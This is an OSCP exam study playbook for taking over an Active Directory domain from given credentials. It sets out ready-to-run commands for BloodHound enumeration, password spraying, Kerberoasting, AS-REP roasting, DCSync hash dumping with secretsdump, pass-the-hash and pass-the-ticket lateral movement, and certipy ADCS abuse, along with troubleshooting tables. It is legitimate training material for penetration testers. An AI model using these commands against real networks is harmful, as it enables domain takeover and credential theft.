---
aliases: [Assumed Breach, AD recon, AD playbook, AD Playbook]
tags: [oscp, ad, playbook]
---
# Playbook

## When

The exam gives you a set of AD credentials and a network range. You do not need to find the first password: you need to turn those credentials into Domain Admin.

## Goal

Enumerate the domain, find the shortest path to a privileged account, and use it to reach every machine in the set.

## Rules that decide the exam

- **The AD set is 3 machines** (typically 10 + 10 + 20 points). Every one of them must be compromised to get the full points: a single DC is not enough.
- **Each machine has its own flag**: `local.txt` for low/medium access, `proof.txt` for elevated access or Domain Admin.
- **Proof**: an **interactive shell** plus the content of the file plus the target IP visible in the **same screenshot** (`ipconfig`, `ifconfig`, `ip addr`). A webshell is not proof.
- **Time-box**: 20–30 minutes per host. If a path stalls, go back to BloodHound and pick the next edge.
- **No DoS, no destructive changes.** Do not delete objects, do not change `krbtgt` twice, do not lock accounts with spraying.
- **Clock skew**: Kerberos fails with more than 5 minutes of difference. Sync before every Kerberos attack.

## Credential table

Keep one table for the whole exam and update it after **every** new credential: Kerberoast, AS-REP, LSASS, a share, a config file.

| User | Secret | Source | Works on |
| --- | --- | --- | --- |
| `<user>` | `<pass>` | initial creds | SMB on `<host>`, LDAP on DC |
| `<user>` | `<ntlm>` | Kerberoast | WinRM on `<host>` |

> After each new row, re-run `nxc smb <range>` and `nxc winrm <range>` with it. This is the strongest multiplier in the exam: one new credential often opens three hosts you already scanned.

## Step 1 — Network recon

```shell
sudo nmap -Pn -p- --min-rate 2000 -oA recon/ad-tcp <range>
sudo nmap -Pn -p 88,135,139,389,445,464,593,636,3268,3269,3389,5985,5986 -sC -sV -oA recon/ad-services <range>
```

> `-Pn` because the hosts may not answer ping. Port 88 = Kerberos, 389/636 = LDAP, 445 = SMB, 5985 = WinRM, 3389 = RDP.

```shell
nxc smb <range> -u <user> -p '<pass>' -d <domain>
```

> `(Pwn3d!)` means the account is local admin on that host: that is your first lateral move.

## Step 2 — Domain enumeration

The initial credentials are **domain** credentials: LDAP, SMB and Kerberos accept them on the DC directly. You do not need a shell on any host to enumerate the domain.

What you need out of this step:

- users, groups (including nested), computers
- password policy, before any spray
- shares with scripts or credentials
- SPNs, for Kerberoasting
- ACL edges, for the BloodHound paths

> Commands for all of it: [[OSCP/TTP/🗄️ Active Directory/Enumeration/Index|Enumeration]]. Start from **Step 1 — From Kali** there.

```shell
bloodhound-python -d <domain> -u <user> -p '<pass>' -ns <dc-ip> -c All --zip
```

> Upload the ZIP in BloodHound and run the built-in queries. Start from **Shortest Paths to Domain Admins** from your owned user.

> **Mark as Owned immediately**: your initial user and every host where you have local admin. BloodHound only shows the shortest paths from owned objects, so without this the graph looks empty of routes.

## Step 3 — Pick the attack from BloodHound

| Edge or finding                             | Attack                                                                     | Note                                                                |
| ------------------------------------------- | -------------------------------------------------------------------------- | ------------------------------------------------------------------- |
| `Kerberoastable`                            | [[OSCP/TTP/🗄️ Active Directory/Credential Access/Kerberoasting\|Kerberoasting]]     | request TGS, crack offline                                          |
| `AS-REP Roastable`                          | [[OSCP/TTP/🗄️ Active Directory/Credential Access/AS-REP Roasting\|AS-REP Roasting]] | pre-auth disabled                                                   |
| `GenericAll` / `GenericWrite` on a user     | targeted Kerberoast or password reset                                      | set an SPN, then roast                                              |
| `GenericAll` / `GenericWrite` on a computer | read LAPS, or [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/RBCD\|RBCD]] | local admin password, or a ticket for that host                     |
| `AddKeyCredentialLink` + ADCS               | Shadow Credentials                                                         | `certipy shadow auto` if a CA is present                            |
| `ForceChangePassword`                       | reset the password                                                         | `net user <user> <pass> /domain`                                    |
| `WriteOwner`                                | take ownership, then `WriteDACL`                                           | two steps: owner first, then grant yourself DCSync                  |
| `GenericAll` / `WriteDACL` / `WriteOwner` on a **GPO** | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/GPO Abuse\|GPO Abuse]] | immediate task as SYSTEM on every host the GPO reaches |
| `WriteDACL`                                 | grant yourself DCSync                                                      | then [[OSCP/TTP/🗄️ Active Directory/Credential Access/DCSync\|DCSync]]       |
| `AddMember` on a group                      | add yourself                                                               | re-login to get the new token                                       |
| `ReadLAPSPassword`                          | [[OSCP/TTP/🗄️ Active Directory/Credential Access/LAPS\|LAPS]]                       | local admin password                                                |
| `AllowedToAct` (RBCD)                       | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/RBCD\|RBCD]]               | write on the computer + an account with an SPN                      |
| `AdminTo`                                   | local admin on that host                                                   | dump LSASS, then move again                                         |
| `CanPSRemote`                               | `evil-winrm`                                                               | WinRM shell as that user                                            |
| `CanRDP`                                    | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/RDP\|RDP]]                 | needs the password, not just the edge                               |
| Session on a host                           | [[OSCP/TTP/🗄️ Active Directory/Credential Access/LSASS\|LSASS]] dump                | steal the session                                                   |
| `DCSync` rights                             | [[OSCP/TTP/🗄️ Active Directory/Credential Access/DCSync\|DCSync]]                   | dump `krbtgt` and all hashes                                        |

> BloodHound shows the edge, not the command. Each row links to the note with the exact syntax.

## Step 4 — Credential attacks

### Password spraying

```shell
nxc smb <dc> -u users.txt -p '<password>' -d <domain> --continue-on-success
```

> One password against many users, never the reverse. Check `--pass-pol` first: a lockout of 3 means at most 2 attempts.

> **Re-spray after every new credential.** Each time you add a row to the credential table, run the spray again across the whole range: it is the strongest multiplier in the exam.

### Kerberoasting

```shell
impacket-GetUserSPNs -request -dc-ip <dc-ip> <domain>/<user>:'<pass>' -outputfile kerb.hash
hashcat -m 13100 kerb.hash <wordlist> -r <rule>
```

> `-request` is what actually asks for the TGS. Without it you only get the list of SPNs.

### AS-REP Roasting

```shell
impacket-GetNPUsers -dc-ip <dc-ip> -request -outputfile asrep.hash <domain>/<user>:'<pass>'
impacket-GetNPUsers -dc-ip <dc-ip> -request -usersfile users.txt -outputfile asrep.hash <domain>/
hashcat -m 18200 asrep.hash <wordlist> -r <rule>
```

> The second form needs no credentials: it tests a user list. The target is `<domain>/` with a trailing slash and no username.

### DCSync

```shell
impacket-secretsdump -just-dc-user krbtgt <domain>/<user>:'<pass>'@<dc-ip>
impacket-secretsdump <domain>/<user>:'<pass>'@<dc-ip>
```

> The second command dumps every hash in the domain. With `krbtgt` you can forge a [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Golden Ticket|Golden Ticket]].

## Step 5 — Lateral movement

| Have                                       | Use                                                                                 |
| ------------------------------------------ | ----------------------------------------------------------------------------------- |
| Password + WinRM open                      | `evil-winrm -i <ip> -u <user> -p '<pass>'`                                          |
| Password + local admin                     | `impacket-psexec <domain>/<user>:'<pass>'@<ip>`                                     |
| NTLM hash + local admin                    | `impacket-wmiexec -hashes :<hash> <domain>/<user>@<ip>`                             |
| TGT / TGS                                  | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass The Ticket\|Pass The Ticket]] |
| Kerberos only                              | `impacket-psexec -k -no-pass <domain>/<user>@<host>`                                |
| Code execution on a host + SMB signing off | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/NTLM Relay\|NTLM Relay]]           |
| PsExec blocked, need SYSTEM                | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Scheduled Tasks & Services\|Scheduled Tasks & Services]] |
| RDP open, need a desktop                   | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/RDP\|RDP]]                          |

> Use the **hostname**, not the IP, for Kerberos: an IP forces NTLM and the ticket is ignored.

### Kerberos from Linux with Impacket

```shell
impacket-getTGT <domain>/<user>:'<pass>' -dc-ip <dc-ip>
export KRB5CCNAME=<user>.ccache
impacket-psexec -k -no-pass <domain>/<user>@<host>.<domain>
```

> `getTGT` writes `<user>.ccache` in the current directory. `-k -no-pass` reads it from `KRB5CCNAME`, so the export is mandatory. The target must be a **hostname** that resolves to the host: add it to `/etc/hosts`.

```shell
impacket-getTGT <domain>/<user> -hashes :<ntlm> -dc-ip <dc-ip>
```

> Same result from an NTLM hash, without the password (overpass the hash).

### Sessions on a host

After local admin on a host, look for privileged users with a session there:

```shell
nxc smb <ip> -u <user> -p '<pass>' --sessions
```

> In BloodHound the same data is the `HasSession` edge. A Domain Admin session on a workstation is a direct path: dump LSASS there and reuse the token or the hash.

> Command reference: [[OSCP/TTP/🗄️ Active Directory/Enumeration/Index|Enumeration]].

### ADCS (if a CA is present)

```shell
certipy find -u <user>@<domain> -p '<pass>' -dc-ip <dc-ip> -vulnerable
```

> Run it on every domain, in the first pass: a single misconfigured template is Domain Admin in one request. Shadow Credentials (`certipy shadow auto`) needs a CA and `GenericAll`/`GenericWrite` on the target. Full path: [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/GPO Abuse|GPO Abuse]] for the GPO side, `certipy` for the certificate side.

## Step 6 — Domain Admin

```shell
impacket-secretsdump <domain>/<admin>:'<pass>'@<dc-ip>
```

> Dump `krbtgt` and the Administrator hash. Then log in to the DC and read `proof.txt`.

> **Proof on the DC**: interactive shell, `type C:\Users\Administrator\Desktop\proof.txt`, and `ipconfig` in the same screenshot. A webshell or a `secretsdump` output is not proof.

```shell
impacket-wmiexec -hashes :<admin-hash> <domain>/administrator@<dc-ip>
```

> If the DC is reachable only through another host, use [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Tools/Ligolo-ng|Ligolo-ng]] or a port forward.

## Common blockers

### Kerberos

| Symptom | Cause | Fix |
| --- | --- | --- |
| `KRB_AP_ERR_SKEW` | clock difference > 5 min | `sudo rdate -n <dc-ip>`, or `sudo ntpdate <dc-ip>` if installed |
| `KRB_AP_ERR_TKT_EXPIRED` | ticket expired | request a new one with `impacket-getTGT` |
| `Cannot find KDC for realm` | realm not in `krb5.conf` | add the domain to `/etc/krb5.conf` |
| `Server not found in Kerberos database` | wrong SPN or hostname | use the FQDN, check the SPN with `setspn -L` |
| Ticket ignored, NTLM used instead | connected by IP | use the hostname, add it to `/etc/hosts` |
| `-k -no-pass` fails | `KRB5CCNAME` not set | `export KRB5CCNAME=<user>.ccache` |

```shell
# check the clock difference before anything else
sudo rdate -n <dc-ip>
date -u

# make the hostname resolvable, Kerberos needs it
echo "<dc-ip> <dc>.<domain>" | sudo tee -a /etc/hosts
```

> Kerberos authenticates the **hostname**, not the IP. If the target is written as an IP, Impacket falls back to NTLM and the ticket is never used.

### Authentication

| Symptom | Cause | Fix |
| --- | --- | --- |
| `STATUS_LOGON_FAILURE` on every host | wrong domain format, or bad password | try `DOMAIN\user`, `user@domain.local`, `-d <domain>` |
| `STATUS_ACCOUNT_LOCKED_OUT` | too many attempts | stop spraying, wait for the lockout window |
| `STATUS_PASSWORD_EXPIRED` | password must be changed | note it, it is still a valid finding |
| `STATUS_ACCESS_DENIED` on a share | valid creds, no permission | try another share or another user |
| `rpc_s_access_denied` on `secretsdump` | no DCSync rights | check the ACL, or use another account |
| Hash does not work | account is not local admin on that host | find a host where it is, or escalate first |

> `STATUS_LOGON_FAILURE` with credentials you know are correct almost always means the domain format. Try all three forms before discarding the credential.

### Services and tools

| Symptom | Cause | Fix |
| --- | --- | --- |
| WinRM refuses | user not in Remote Management Users | use SMB or WMI instead |
| `5985` filtered | WinRM not enabled | use `impacket-psexec` or `wmiexec` on 445 |
| `445` filtered | SMB blocked | use WinRM, or pivot through another host |
| BloodHound empty | wrong `-ns` | point `-ns` at the DC, not the target |
| BloodHound shows no paths | nothing marked as Owned | mark your user and hosts as Owned |
| `nxc` says `Pwn3d!` but no shell | local admin, service blocked | try `wmiexec`, `smbexec`, or `atexec` |
| hashcat cracks nothing | wrong mode | `-m 13100` Kerberoast, `-m 18200` AS-REP, `-m 1000` NTLM |

> If one protocol is blocked, the credential is still valid: change the transport, not the credential.

### Quick triage

```shell
# is the credential valid at all?
nxc smb <dc> -u <user> -p '<pass>' -d <domain>

# where is it admin?
nxc smb <range> -u <user> -p '<pass>' -d <domain>

# is Kerberos usable?
impacket-getTGT <domain>/<user>:'<pass>' -dc-ip <dc-ip>
```

> Run these three before debugging anything else. They separate "wrong credential" from "wrong protocol" from "wrong host".

## Next

| Finding | Go to |
| --- | --- |
| Credentials on a share | reuse them, then re-run `nxc smb` |
| Local admin on a host | dump LSASS, then move again |
| Domain Admin | dump the DC, read `proof.txt` |
| Need enumeration commands | [[OSCP/TTP/🗄️ Active Directory/Enumeration/Index\|Enumeration]] |
| Need the theory | [[OSCP/TTP/🗄️ Active Directory/Credential Access/Notes Theory\|Notes Theory]] |

## Related

- [[OSCP/TTP/🗄️ Active Directory/Checklist|Checklist]] — the tick-list for this playbook
- [[OSCP/TTP/🗄️ Active Directory/Enumeration/Index|Enumeration]]
- [[OSCP/TTP/🗄️ Active Directory/Enumeration/Tools/Bloodhound|Bloodhound]]
- [[OSCP/TTP/🗄️ Active Directory/Credential Access/Notes Theory|Notes Theory]]
- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/139,445 SMB/Tools/NetExec|nxc]]
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Tools/Ligolo-ng|Ligolo-ng]]
